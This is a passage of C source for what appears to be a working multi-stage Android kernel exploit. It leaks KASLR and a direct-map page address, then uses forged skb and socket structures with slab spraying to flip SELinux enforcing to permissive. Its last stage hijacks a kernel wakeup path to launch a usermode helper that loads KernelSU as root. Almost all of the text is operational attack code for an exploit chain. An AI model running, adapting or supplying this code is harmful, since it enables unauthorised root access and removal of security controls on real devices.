		dsent = decoy_fire_b_split(&ds, focus_cpu, early);
		if (dsent != dc || ds.incomplete || ds.ooo < dc) {
			fprintf(stderr,
				"SELFTEST decoy_split fire sent=%u/%u ooo=%u incomplete=%d\n",
				dsent, dc, ds.ooo, ds.incomplete ? 1 : 0);
			decoy_close_clean(&ds);
			return 1;
		}
		fprintf(stderr,
			"SELFTEST decoy_split ok pairs=%u early=%u ooo=%u\n",
			dc, early, ds.ooo);
		decoy_close_clean(&ds);
	}
	{
		struct full_socket_pair cup[64];
		unsigned int ci;

		memset(cup, 0, sizeof(cup));
		for (ci = 0; ci < 64U; ci++)
			cup[ci].tx = cup[ci].rx = -1;
		rc = full_establish_pairs_parallel(cup, 64U, 0);
		if (rc != 0) {
			fprintf(stderr, "SELFTEST parallel_pairs rc=%d\n", rc);
			return 1;
		}
		rc = full_arm_guards(cup, 16U, 48U);
		if (rc != 0) {
			fprintf(stderr, "SELFTEST parallel_pairs arm rc=%d\n", rc);
			return 1;
		}
		rc = full_drain_guards(cup, 16U, 48U);
		if (rc != 0) {
			fprintf(stderr, "SELFTEST parallel_pairs drain rc=%d\n", rc);
			return 1;
		}
		for (ci = 0; ci < 64U; ci++) {
			if (cup[ci].tx >= 0)
				close(cup[ci].tx);
			if (cup[ci].rx >= 0)
				close(cup[ci].rx);
		}
	}
	{
		rc = ensure_topup_pool(256U, 0);
		if (rc != 0) {
			fprintf(stderr, "SELFTEST topup pool rc=%d\n", rc);
			return 1;
		}
		rc = full_arm_guards(g_topup_pool, 0U, 256U);
		if (rc != 0) {
			fprintf(stderr, "SELFTEST topup arm rc=%d\n", rc);
			return 1;
		}
		g_topup_armed = 256U;
		rc = full_drain_topup_guards();
		if (rc != 0) {
			fprintf(stderr, "SELFTEST topup drain rc=%d\n", rc);
			return 1;
		}
		/* Reuse the same topup sockets for a second arm/drain cycle. */
		rc = full_arm_guards(g_topup_pool, 0U, 256U);
		if (rc != 0) {
			fprintf(stderr, "SELFTEST topup rearm rc=%d\n", rc);
			return 1;
		}
		g_topup_armed = 256U;
		rc = full_drain_topup_guards();
		if (rc != 0) {
			fprintf(stderr, "SELFTEST topup redrain rc=%d\n", rc);
			return 1;
		}
	}
	fprintf(stderr, "SELFTEST OK\n");
	return 0;
}

static int choose_quiet_q_cpu(const int *pref, unsigned int npref,
			      int old_cpu, int morph_cpu, int v_cpu)
{
	uint64_t nr[8] = { 0 };
	bool have_nr = false;
	cpu_set_t allowed;
	FILE *f;
	char line[512];
	unsigned int i;

	if (sched_getaffinity(0, sizeof(allowed), &allowed) != 0)
		CPU_ZERO(&allowed);
	f = fopen("/proc/softirqs", "r");
	if (f != NULL) {
		while (fgets(line, sizeof(line), f) != NULL) {
			char *p = strstr(line, "NET_RX:");
			char *save = NULL;
			char *tok;
			unsigned int cpu = 0;

			if (p == NULL)
				continue;
			tok = strtok_r(p + 7, " \t\r\n", &save);
			while (tok != NULL && cpu < 8U) {
				nr[cpu] = strtoull(tok, NULL, 10);
				cpu++;
				tok = strtok_r(NULL, " \t\r\n", &save);
			}
			if (cpu != 0)
				have_nr = true;
			break;
		}
		fclose(f);
	}
	if (have_nr) {
		uint64_t min = UINT64_MAX;

		for (i = 0; i < 8U; i++) {
			if (!CPU_ISSET(i, &allowed) || nr[i] == 0)
				continue;
			if (nr[i] < min)
				min = nr[i];
		}
		if (min != UINT64_MAX) {
			uint64_t limit = min * 100ULL + 500000ULL;

			for (i = 0; i < npref; i++) {
				int cpu = pref[i];

				if (cpu < 0 || cpu >= 8)
					continue;
				if (cpu == old_cpu || cpu == morph_cpu ||
				    cpu == v_cpu)
					continue;
				if (!CPU_ISSET(cpu, &allowed))
					continue;
				if (nr[cpu] <= limit) {
					fprintf(stderr,
						"QUIET_CPU q=%d net_rx=%llu limit=%llu\n",
						cpu,
						(unsigned long long)nr[cpu],
						(unsigned long long)limit);
					return cpu;
				}
			}
		}
	}
	{
		bool used[8] = { false };
		int cpu;

		used[old_cpu >= 0 && old_cpu < 8 ? old_cpu : 0] = true;
		used[morph_cpu >= 0 && morph_cpu < 8 ? morph_cpu : 0] = true;
		used[v_cpu >= 0 && v_cpu < 8 ? v_cpu : 0] = true;
		cpu = choose_cpu2(pref, npref, used);
		return cpu;
	}
}

/* Map the three working pages.  This MUST happen after keeper_start():
 * keeper children fork() early; a fork after pageU is mapped makes the
 * parent's mapping write-protected (COW), so the first write in
 * build_controlled_page() would move pageU to a fresh physical page while
 * P (the direct-map alias recorded by the Stage A vmsplice leak) still
 * points at the old, now-stale page.  The forged sock_wfree() then reads
 * zero sk_wmem_alloc/sk_write_space and the purge oopses. */
static int map_work_pages(void)
{
	pageA = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	pageB = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	pageU = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (pageA == MAP_FAILED || pageB == MAP_FAILED || pageU == MAP_FAILED) {
		perror("mmap");
		return 1;
	}
	memset(pageA, 'A', 4096);
	memset(pageB, 'B', 4096);
	memset(pageU, 0, 4096);
	/* Keep pageU unevictable/unmovable and pinned for the whole run so
	 * the direct-map alias P recorded by Stage A cannot go stale before
	 * Stage C builds the forged sock/waitqueue on this page. */
	(void)mlock(pageU, 4096);
	{
		int pin_err = pageu_pin_hold();

		if (pin_err != 0)
			fprintf(stderr,
				"PAGEU_PIN_WARN errno=%d (continuing without pin)\n",
				pin_err);
	}
	return 0;
}

static bool valid_ksu_package_env(void)
{
	const char *p = getenv("KSU_PACKAGE");
	size_t n, i;

	if (p == NULL || p[0] == '\0')
		return true;
	n = strlen(p);
	if (n > 64)
		return false;
	for (i = 0; i < n; i++) {
		unsigned char c = (unsigned char)p[i];

		if (!((c >= 'a' && c <= 'z') ||
		      (c >= 'A' && c <= 'Z') ||
		      (c >= '0' && c <= '9') ||
		      c == '.' || c == '_' || c == '-'))
			return false;
	}
	return true;
}

/* Fault the UMH helper binary into the page cache before we trigger it.
 * STAGEC_TRIGGERED -> helper's first marker line was a constant 0.89 s in
 * two consecutive runs; a cold exec of the 715 KB static helper is one of
 * the two candidates (the other is a fixed kernel-side UMH delay, which
 * HELPER_MONO_MS / TRIGGER_MONO_MS below will tell apart).  Reading the
 * file once at startup costs a few ms and removes the I/O component. */
static void prefault_file(const char *path)
{
	int fd = open(path, O_RDONLY | O_CLOEXEC);
	char buf[65536];
	ssize_t n;

	if (fd < 0) {
		fprintf(stderr, "PREFAULT open_failed=%s errno=%d\n", path, errno);
		return;
	}
	while ((n = read(fd, buf, sizeof(buf))) > 0)
		;
	close(fd);
}

int main(int argc, char **argv)
{
	static const int old_pref[] = { 7, 6, 2, 1, 0, 3, 4, 5 };
	static const int morph_pref[] = { 3, 2, 1, 0, 4, 5, 6, 7 };
	static const int v_pref[] = { 4, 5, 6, 7, 3, 2, 1, 0 };
	static const int q_pref[] = { 6, 5, 4, 7, 3, 2, 1, 0 };
	static unsigned char *old_payload;
	const char *profile_path = NULL;
	const char *helper_path = "/data/local/tmp/umh_ksu_helper";
	const char *marker_path = "/data/local/tmp/ksu_load_marker.txt";
	bool leak_only = false;
	bool check_only = false;
	bool selftest = false;
	size_t old_len = DEFAULT_OLD_LEN;
	unsigned int filter_len = 0, pay_count = DEFAULT_FILTER_PAY;
	struct sock_filter *filter;
	struct distinct_config base_config;
	uint64_t slide = 0, P = 0;
	unsigned int idx;
	unsigned int port_base_shift = 0;
	unsigned int max_bands = 4;
	bool have_slide = false;
	char perr[256];
	int i;

	g_main_argc = argc;
	g_main_argv = argv;
	(void)setsid();
	/* Do not let a privileged launch wrapper's parent-death signal turn
	 * into a SIGKILL if the launching shell exits. */
	(void)prctl(PR_SET_PDEATHSIG, 0);
	(void)signal(SIGPIPE, SIG_IGN);
	setvbuf(stdout, NULL, _IONBF, 0);
	setvbuf(stderr, NULL, _IONBF, 0);
	raise_nofile_limit();
	decoy_capture_allowed_cpus();
	for (i = 1; i < argc; i++) {
		if (!strcmp(argv[i], "--profile") && i + 1 < argc)
			profile_path = argv[++i];
		else if (!strncmp(argv[i], "--profile=", 10))
			profile_path = argv[i] + 10;
		else if (!strcmp(argv[i], "--helper") && i + 1 < argc)
			helper_path = argv[++i];
		else if (!strcmp(argv[i], "--marker") && i + 1 < argc)
			marker_path = argv[++i];
		else if (!strcmp(argv[i], "--leak-only"))
			leak_only = true;
		else if (!strcmp(argv[i], "--check"))
			check_only = true;
		else if (!strcmp(argv[i], "--selftest"))
			selftest = true;
		else {
			fprintf(stderr,
				"usage: %s --profile PATH [--helper PATH] [--marker PATH]\n"
				"          [--check] [--selftest] [--leak-only]\n",
				argv[0]);
			return 1;
		}
	}
	if (!valid_ksu_package_env()) {
		fprintf(stderr, "KSU_PACKAGE_INVALID\n");
		return 1;
	}
	if (!profile_path) {
		profile_path = getenv(CVE143204_PROFILE_ENV);
		if (!profile_path || !profile_path[0])
			profile_path = CVE143204_PROFILE_DEFAULT;
	}
	if (cve143204_profile_load(profile_path, &g_prof, perr, sizeof(perr)) != 0) {
		fprintf(stderr, "PROFILE_LOAD_FAILED %s\n", perr);
		return 1;
	}
	if (cve143204_profile_check_runtime(&g_prof, perr, sizeof(perr)) != 0) {
		fprintf(stderr, "PROFILE_RUNTIME_FAILED %s\n", perr);
		return 1;
	}
	if (strcmp(g_prof.chain, "umh-61821") != 0) {
		fprintf(stderr, "PROFILE_CHAIN_MISMATCH got=\"%s\"\n", g_prof.chain);
		return 1;
	}
	printf("PROFILE %s release=%s label=\"%s\" chain=%s\n", profile_path,
	       g_prof.release, g_prof.label, g_prof.chain);
	if (check_only) {
		printf("CHECK_OK slide=[0x%llx,0x%llx) align=0x%llx ops=0x%llx selinux=0x%llx\n",
		       g_prof.slide_min, g_prof.slide_max, g_prof.slide_align,
		       g_prof.sym_user_page_pipe_buf_ops, g_prof.sym_selinux_state);
		return 0;
	}
	{
		int nr = setpriority(PRIO_PROCESS, 0, -20);
		fprintf(stderr, "NICE rc=%d errno=%d\n", nr, errno);
	}
	install_signal_handlers();
	global_deadline_ns = monotonic_ns() + UINT64_C(1800000000000);
	if (selftest) {
		if (map_work_pages() != 0)
			return 1;
		return run_selftest(helper_path, marker_path);
	}
	/* Stages B/C purge a hazardous OOO tree with connect(AF_UNSPEC).
	 * By default the deterministic decoy safety layer fills any stale
	 * fclone slot with a valid one-node OOO skb (or the fake kmalloc-512
	 * skb) so an unverified purge does not walk a freed SLUB object.
	 * Setting REQUIRE_VERIFY=1 restores the hard requirement for an
	 * external VERIFY_DIR (or SHELL_SLAB_GATE) oracle. */
	if (!leak_only && getenv("REQUIRE_VERIFY") != NULL &&
	    atoi(getenv("REQUIRE_VERIFY")) != 0 &&
	    !allow_unverified_purge() && !shell_slab_gate_enabled() &&
	    (!getenv("VERIFY_DIR") || !getenv("VERIFY_DIR")[0])) {
		fprintf(stderr,
			"VERIFY_REQUIRED: REQUIRE_VERIFY=1 set but no VERIFY_DIR/SHELL_SLAB_GATE\n");
		return 1;
	}
	fprintf(stderr, "PURGE_MODE deterministic-decoy%s\n",
		(getenv("VERIFY_DIR") && getenv("VERIFY_DIR")[0]) ?
		"+external-verify" : "");
	if (shell_slab_gate_enabled()) {
		struct slabinfo_stat st;

		if (slabinfo_read("skbuff_fclone_cache", &st) != 0 ||
		    slabinfo_read("kmalloc-512", &st) != 0) {
			fprintf(stderr,
				"SLABGATE_UNAVAILABLE: SHELL_SLAB_GATE=1 requires readable /proc/slabinfo (shell/Shizuku domain)\n");
			return 1;
		}
	}
	keeper_start();
	if (!keeper_available()) {
		fprintf(stderr, "KEEPER_UNAVAILABLE: refusing to run hazardous chain without a keeper process\n");
		return 1;
	}
	if (map_work_pages() != 0)
		return 1;
	distinct_storm_prepare();
	{
		const char *e = getenv("OLD_LEN");
		if (e) {
			unsigned long v = strtoul(e, NULL, 0);
			if (v >= 1 && v <= 4 * 1024 * 1024)
				old_len = v;
		}
	}
	old_payload = malloc(old_len);
	if (!old_payload)
		return 1;
	{
		const char *pe = getenv("OLD_PP");
		memset(old_payload, (pe && atoi(pe) != 0) ? 'P' : (old_len == 1 ? 'P' : 'A'), old_len);
		old_payload[0] = 'P';
		{
			const char *oc = getenv("OLD_CH");
			if (oc && oc[0])
				old_payload[0] = oc[0];
		}
	}
	lab_old_payload = old_payload;
	lab_old_payload_len = old_len;
	{
		const char *e = getenv("FILTER_PAY");
		if (e) {
			unsigned long v = strtoul(e, NULL, 0);
			if (v >= 1 && v <= 4000)
				pay_count = (unsigned int)v;
		}
		filter = step_build_filter2(pay_count, &filter_len);
	}
	if (!filter) {
		fprintf(stderr, "filter build failed\n");
		return 1;
	}
	lab_filter_len = filter_len;
	{
		const char *e = getenv("OLD_DELAY_US");
		if (e)
			lab_old_delay_us = (unsigned int)strtoul(e, NULL, 0);
	}
	{
		const char *e = getenv("DELAY_US");
		if (e) {
			unsigned long v = strtoul(e, NULL, 0);
			for (unsigned int k = 0; k < FULL_LEAK_MAX_STAGES; k++)
				full_leak_delay_us[k] = (unsigned int)v;
		}
	}
	{
		uint64_t pf0 = monotonic_ns();

		prefault_file(helper_path);
		fprintf(stderr, "PREFAULT_HELPER %s cost_us=%llu\n", helper_path,
			(unsigned long long)((monotonic_ns() - pf0) / 1000U));
	}
	printf("STAGEBC PID=%d uid=%d filter_len=%u old_len=%zu delay0=%u helper=%s\n",
	       getpid(), getuid(), filter_len, old_len, full_leak_delay_us[0],
	       helper_path);
	fflush(stdout);

	memset(&base_config, 0, sizeof(base_config));
	base_config.attempts = FULL_GATE_ATTEMPTS_PER_STAGE;
	base_config.lead_ns = 0U;
	base_config.q_lag_ns = 2000U;
	base_config.v_lag_ns = 0U;
	base_config.x_divs = 0U;
	base_config.delay_us = full_leak_delay_us[0];
	{
		const char *ps = getenv("PORT_SHIFT");
		const char *bs = getenv("STAGE_BANDS");
		if (ps)
			lab_port_shift = (unsigned int)strtoul(ps, NULL, 0);
		if (bs) {
			unsigned long v = strtoul(bs, NULL, 0);
			if (v >= 1UL && v <= 5UL)
				max_bands = (unsigned int)v;
		}
		port_base_shift = lab_port_shift;
		/* Keep q_port = 20000 + shift + 4096 + slot(<=1279) <= 65535. */
		if (port_base_shift > 40160U)
			max_bands = 1U;
		else {
			unsigned int limit = (40160U - port_base_shift) / 8192U + 1U;
			if (max_bands > limit)
				max_bands = limit;
		}
		if (max_bands < 1U)
			max_bands = 1U;
	}

	{
		bool used[8] = { false };
		int old_cpu = choose_cpu2(old_pref, 8, used);
		int morph_cpu = choose_cpu2(morph_pref, 8, used);
		int v_cpu = choose_cpu2(v_pref, 8, used);
		int q_cpu = -1;
		int cpus[4];
		{
			const char *e;
			if ((e = getenv("OLD_CPU"))) old_cpu = atoi(e);
			if ((e = getenv("MORPH_CPU"))) morph_cpu = atoi(e);
			if ((e = getenv("V_CPU"))) v_cpu = atoi(e);
			if ((e = getenv("Q_CPU")))
				q_cpu = atoi(e);
			else
				q_cpu = choose_quiet_q_cpu(q_pref, 8, old_cpu,
							   morph_cpu, v_cpu);
		}
		cpus[0] = old_cpu; cpus[1] = morph_cpu;
		cpus[2] = v_cpu; cpus[3] = q_cpu;

		if (old_cpu < 0 || morph_cpu < 0 || v_cpu < 0 || q_cpu < 0) {
			fprintf(stderr, "insufficient CPUs\n");
			return 1;
		}
		printf("CPUS old=%d morph=%d v=%d q=%d\n", old_cpu, morph_cpu,
		       v_cpu, q_cpu);

		/* ---- Stage A: KASLR leak + controlled page P ---- */
		for (idx = 0; idx < FULL_LEAK_MAX_STAGES; idx++) {
			struct full_leak_stage stage;
			unsigned int rot = getenv("NO_ROT") ? 0U : (idx & 3U);
			int oc = cpus[rot], mc = cpus[(rot + 1U) & 3U];
			int vc = cpus[(rot + 2U) & 3U], qc = cpus[(rot + 3U) & 3U];
			int e;
			fprintf(stderr, "=== STAGEA attempt stage=%u delay=%u cpus=%d/%d/%d/%d ===\n",
				idx, full_leak_delay_us[idx], oc, mc, vc, qc);
			e = full_run_leak_stage(&stage, idx, &base_config, filter,
						oc, mc, vc, qc, &slide);
			if (!e)
				continue;
			{
				uint64_t pg = leak_user_page_value;
				uint64_t pf = (pg - g_prof.vmemmap_start) /
					      g_prof.struct_page_size;

				P = g_prof.page_offset + (pf << 12);
				if (P == 0) {
					fprintf(stderr, "STAGEA_FAILED zero P\n");
					continue;
				}
				printf("STAGEA_SUCCESS stage=%u slide=0x%llx page=0x%llx P=0x%llx\n",
				       idx, (unsigned long long)slide,
				       (unsigned long long)pg,
				       (unsigned long long)P);
				fflush(stdout);
				{
					char sp[1200];
					int sn = snprintf(sp, sizeof(sp), "%s.slide", marker_path);
					if (sn > 0 && sn < (int)sizeof(sp)) {
						FILE *sf = fopen(sp, "w");
						if (sf) {
							fprintf(sf, "%llx\n", (unsigned long long)slide);
							fclose(sf);
							chmod(sp, 0444);
						}
					}
				}
				have_slide = true;
				break;
			}
		}
		if (have_slide) {
			int pin_err = pageu_pin_hold();

			if (pin_err != 0)
				fprintf(stderr,
					"PAGEU_PIN_WARN errno=%d (continuing without pin)\n",
					pin_err);
			else
				fprintf(stderr, "PAGEU_PIN ok\n");
		}
		if (!have_slide) {
			fprintf(stderr, "STAGEA_FAILED all leak stages exhausted\n");
			if (getenv("UAR_EXIT_ON_LEAK") != NULL &&
			    atoi(getenv("UAR_EXIT_ON_LEAK")) != 0)
				_exit(1);
			pause_retain("leak_failed");
		}
		if (leak_only) {
			fprintf(stderr, "LEAK_ONLY_DONE\n");
			if (getenv("UAR_EXIT_ON_LEAK") != NULL &&
			    atoi(getenv("UAR_EXIT_ON_LEAK")) != 0)
				_exit(0);
			pause_retain("leak_only");
		}

		/* ---- Stage B: selinux_state.enforcing 1 -> 0 ---- */
		{
			int reclaim_cpus[4] = { cpus[3], cpus[2], cpus[1], cpus[0] };
			bool done_b = false;
			unsigned int slot;
			unsigned int band;
			int enf_before = read_enforce_value();

			/* Stage C always consumes g_persistent_drain, so its
			 * opt[448] payload and initial drain pool must be
			 * initialized even when Stage B is skipped because
			 * SELinux is already permissive. */
			{
				int err = predrain_prepare_persistent(
					&g_persistent_drain, reclaim_cpus, 4U);

				if (err != 0) {
					fprintf(stderr,
						"STAGEB_PREDRAIN_FAILED errno=%d\n",
						err);
					pause_retain("stageB_predrain");
				}
			}

			/* The fake skb destructor subtracts 1 from the 32-bit
			 * word holding bool selinux_state.enforcing.  It is only
			 * safe when enforcing is exactly 1 (word 0x101 -> 0x100).
			 * If a previous round/helper left SELinux permissive
			 * already, subtracting again would underflow the word
			 * (0x100 -> 0x0ff => enforcing=255, initialized=0) and
			 * make the "enforce==0" gate unable to distinguish a
			 * decoy safe-miss from a fake hit.  Skip Stage B when
			 * already permissive, and refuse to run on a corrupted
			 * value. */
			if (enf_before == 0) {
				fprintf(stderr,
					"STAGEB_SKIP_ALREADY_PERMISSIVE enforce=0\n");
				fflush(stderr);
				printf("STAGEB_SKIPPED slide=0x%llx target=0x%llx enforce=0 skipped=1\n",
				       (unsigned long long)slide,
				       (unsigned long long)(g_prof.sym_selinux_state +
							    slide +
							    g_prof.selinux_enforcing_off));
				fflush(stdout);
				goto stage_b_done;
			}
			if (enf_before == -2) {
				fprintf(stderr,
					"STAGEB_BAD_ENFORCE value=corrupted; refusing blind Stage B\n");
				fflush(stderr);
				pause_retain("stageB_bad_enforce");
			}
			/* -3 (selinuxfs EACCES) is the normal app-domain view
			 * while Enforcing is 1, and -1 is treated conservatively
			 * as enforcing as well. */

			if (build_fake_ctl(slide, 0, P) != 0) {
				fprintf(stderr, "STAGEB_FAKE_BUILD_FAILED\n");
				pause_retain("stageB_build");
			}
			if (spray_prepare(reclaim_cpus) != 0) {
				fprintf(stderr, "STAGEB_SPRAY_PREPARE_FAILED\n");
				pause_retain("stageB_prepare");
			}
			for (band = 0; band < max_bands && !done_b; band++) {
				lab_port_shift = port_base_shift + band * 8192U;
				fprintf(stderr, "=== STAGEB BAND %u shift=%u ===\n",
					band, lab_port_shift);
				for (slot = 0; slot < 11U && !done_b; slot++) {
					struct full_exploit_stage stage;

					fprintf(stderr, "=== STAGEB WRITE slot=%u ===\n", slot);
					done_b = full_run_cmsg_stage(&stage, slot, &base_config,
								     filter, cpus[0], cpus[1],
								     cpus[2], cpus[3],
								     &g_persistent_drain);
					if (done_b && read_enforce_value() != 0) {
						fprintf(stderr,
							"STAGEB_SAFE_MISS slot=%u enforce=%d; retrying without shutdown\n",
							slot, read_enforce_value());
						bump_flush_pool();
						decoy_dispose_after_purge(&stage.decoys, cpus[3]);
						spray_retire();
						if (spray_prepare(reclaim_cpus) != 0) {
							fprintf(stderr,
								"STAGEB_SPRAY_REPREPARE_FAILED\n");
							pause_retain("stageB_prepare");
						}
						done_b = false;
					} else if (done_b) {
						decoy_dispose_after_purge(&stage.decoys, cpus[3]);
					}
				}
			}
			if (!done_b) {
				fprintf(stderr, "STAGEB_GATE_MISSED\n");
				spray_teardown();
				pause_retain("stageB_gate_miss");
			}
			spray_retire();
			{
				int enf = read_enforce_value();

				if (enf != 0) {
					fprintf(stderr, "STAGEB_VERIFY_FAIL enforce=%d\n", enf);
					pause_retain("stageB_verify");
				}
			}
			printf("STAGEB_TRIGGERED slide=0x%llx target=0x%llx enforce=0\n",
			       (unsigned long long)slide,
			       (unsigned long long)(g_prof.sym_selinux_state + slide +
						    g_prof.selinux_enforcing_off));
			fflush(stdout);
stage_b_done:;
		}

		/* ---- Stage C: UMH via sock_wfree -> wakequeue -> aio_poll_wake ---- */
		{
			int reclaim_cpus[4] = { cpus[3], cpus[2], cpus[1], cpus[0] };
			bool done_c = false;
			unsigned int slot;
			unsigned int band;

			if (build_controlled_page(pageU, slide, P, helper_path,
						  marker_path) != 0) {
				fprintf(stderr, "STAGEC_PAGE_BUILD_FAILED\n");
				pause_retain("stageC_build");
			}
			if (build_fake_ctl(slide, 1, P) != 0) {
				fprintf(stderr, "STAGEC_FAKE_BUILD_FAILED\n");
				pause_retain("stageC_fake");
			}
			if (spray_prepare(reclaim_cpus) != 0) {
				fprintf(stderr, "STAGEC_SPRAY_PREPARE_FAILED\n");
				pause_retain("stageC_prepare");
			}
			(void)unlink(marker_path);
			for (band = 0; band < max_bands && !done_c; band++) {
				lab_port_shift = port_base_shift + band * 8192U;
				fprintf(stderr, "=== STAGEC BAND %u shift=%u ===\n",
					band, lab_port_shift);
				for (slot = 11; slot < 24U && !done_c; slot++) {
					struct full_exploit_stage stage;
					int marker_seen = 0;

					fprintf(stderr, "=== STAGEC UMH slot=%u ===\n", slot);
					done_c = full_run_cmsg_stage(&stage, slot, &base_config,
								     filter, cpus[0], cpus[1],
								     cpus[2], cpus[3],
								     &g_persistent_drain);
					if (!done_c)
						continue;
					for (i = 0; i < 5000; i++) {
						if (access(marker_path, R_OK) == 0) {
							marker_seen = 1;
							break;
						}
						usleep(1000);
					}
					if (marker_seen) {
						decoy_dispose_after_purge(&stage.decoys, cpus[3]);
						break;
					}
					fprintf(stderr,
						"STAGEC_SAFE_MISS slot=%u; retrying without shutdown\n",
						slot);
					bump_flush_pool();
					decoy_dispose_after_purge(&stage.decoys, cpus[3]);
					spray_retire();
					if (spray_prepare(reclaim_cpus) != 0) {
						fprintf(stderr,
							"STAGEC_SPRAY_REPREPARE_FAILED\n");
						pause_retain("stageC_prepare");
					}
					done_c = false;
				}
			}
			if (!done_c) {
				fprintf(stderr, "STAGEC_GATE_MISSED\n");
				spray_teardown();
				pause_retain("stageC_gate_miss");
			}
			if (getenv("STAGEC_DIAG")) {
				unsigned char *pg = pageU;
				size_t work = FAKE_WAIT_OFF + g_prof.poll_work_delta;
				uint64_t wdata = 0, wnext = 0, wprev = 0, cptr = 0;
				uint32_t wmem = 0, retval = 0, cdone = 0;
				uint64_t hnext = 0, hprev = 0, enext = 0, eprev = 0;
				memcpy(&wdata, pg + work, 8);
				memcpy(&wnext, pg + work + 8, 8);
				memcpy(&wprev, pg + work + 16, 8);
				memcpy(&cptr, pg + work + g_prof.sub_complete_off, 8);
				memcpy(&wmem, pg + FAKE_SOCK_OFF + g_prof.sk_wmem_alloc_off, 4);
				memcpy(&retval, pg + work + 0x44, 4);
				memcpy(&cdone, pg + FAKE_COMPL_OFF, 4);
				memcpy(&hnext, pg + FAKE_WQ_OFF + g_prof.socket_wq_head_off, 8);
				memcpy(&hprev, pg + FAKE_WQ_OFF + g_prof.socket_wq_head_off + 8, 8);
				memcpy(&enext, pg + FAKE_WAIT_OFF + g_prof.wait_entry_off, 8);
				memcpy(&eprev, pg + FAKE_WAIT_OFF + g_prof.wait_entry_off + 8, 8);
				printf("STAGEC_DIAG sched=%u wmem=%u wdata=0x%llx wnext=0x%llx wprev=0x%llx func=0x%llx cptr=0x%llx retval=%d cdone=%u head=0x%llx/0x%llx entry=0x%llx/0x%llx enforce=%d\n",
				       pg[FAKE_WAIT_OFF - g_prof.poll_work_sched_back],
				       wmem, (unsigned long long)wdata,
				       (unsigned long long)wnext,
				       (unsigned long long)wprev,
				       (unsigned long long)(*(uint64_t *)(pg + work + g_prof.work_func_off)),
				       (unsigned long long)cptr, (int)retval, cdone,
				       (unsigned long long)hnext,
				       (unsigned long long)hprev,
				       (unsigned long long)enext,
				       (unsigned long long)eprev,
				       read_enforce());
				fflush(stdout);
			}
			spray_retire();
			printf("STAGEC_TRIGGERED slide=0x%llx P=0x%llx\n",
			       (unsigned long long)slide,
			       (unsigned long long)P);
			fprintf(stderr, "TRIGGER_MONO_MS=%llu\n",
				(unsigned long long)(monotonic_ns() /
						     UINT64_C(1000000)));
			fflush(stdout);
			wait_for_marker_or_pause(marker_path, 20U);
			{
				int wait_rc = wait_for_helper_done(marker_path,
								   120U);
				int marker_done = marker_contains(marker_path,
								  "KSU_HELPER_DONE");
				int result_live = marker_contains(marker_path,
								  "RESULT=KSU_LIVE");
				int inferred = 0;
				int enf_after = -1;

				if (!marker_done && wait_rc == 1 &&
				    marker_contains(marker_path,
						    "LATE_LOAD_BEGIN")) {
					/* Marker truncated because Kernelsu
					 * flipped SELinux to enforcing.  The
					 * helper only exits without writing
					 * KSU_HELPER_DONE after module load if
					 * enforcing actually flipped to 1;
					 * a failed late-load would leave 0 and
					 * still write its marker lines.  From
					 * the app domain Enforcing is visible
					 * only as selinuxfs EACCES (-3). */
					enf_after = read_enforce_value();
					if (enf_after == 1 ||
					    enf_after == -3) {
						inferred = 1;
						marker_done = 1;
						result_live = 1;
					}
				}
				{
					int fd = open(marker_path,
						      O_RDONLY | O_CLOEXEC);
					char buf[32768];
					ssize_t n;

					printf("UMH_MARKER_FOUND %s\n",
					       marker_path);
					if (fd >= 0) {
						n = read(fd, buf, sizeof(buf) - 1);
						close(fd);
						if (n > 0) {
							buf[n] = 0;
							printf("UMH_MARKER_BEGIN\n%s\nUMH_MARKER_END\n",
							       buf);
						}
					}
				}
				printf("UMH_HELPER_DONE=%d UMH_RESULT_LIVE=%d UMH_INFERRED=%d ENFORCE_AFTER=%d\n",
				       marker_done, result_live, inferred,
				       enf_after >= 0 ? enf_after :
				       read_enforce_value());
				fflush(stdout);
			}
			if (getenv("UAR_EXIT_AFTER_DONE") != NULL &&
			    atoi(getenv("UAR_EXIT_AFTER_DONE")) != 0) {
				/* 1.85: ~70k fd 的 close 实测 0.19s，是 App
				 * 眼里的「漏洞链总耗时」的尾巴，也是 KSU
				 * 加载前的空等。fork 一个孤儿：它继承 fd
				 * 表并把真正的 close 放到后台做，父进程
				 * 立刻 _exit —— 父进程退出时只做 70k 次
				 * fput 引用计数递减（子进程还持着），不走
				 * socket 析构。子进程先把自己的 0/1/2 换成
				 * /dev/null，App 读管道才会在父进程退出时
				 * 立刻看到 EOF。hazard fd 在 keeper 进程里，
				 * 不在这张表上，所以后台关的只是安全池。 */
				if (getenv("UAR_DEFER_RELEASE") == NULL ||
				    atoi(getenv("UAR_DEFER_RELEASE")) != 0) {
					pid_t holder = fork();

					if (holder == 0) {
						int dn = open("/dev/null",
							      O_RDWR);

						if (dn >= 0) {
							(void)dup2(dn, 0);
							(void)dup2(dn, 1);
							(void)dup2(dn, 2);
							if (dn > 2)
								(void)close(dn);
						}
						(void)setsid();
						release_safe_pools_parallel();
						_exit(0);
					}
					if (holder < 0)
						release_safe_pools_parallel();
				} else {
					release_safe_pools_parallel();
				}
				fprintf(stderr, "UAR_DONE_EXIT\n");
				_exit(0);
			}
			pause_retain("umh_done");
		}
	}
	return 0;
}
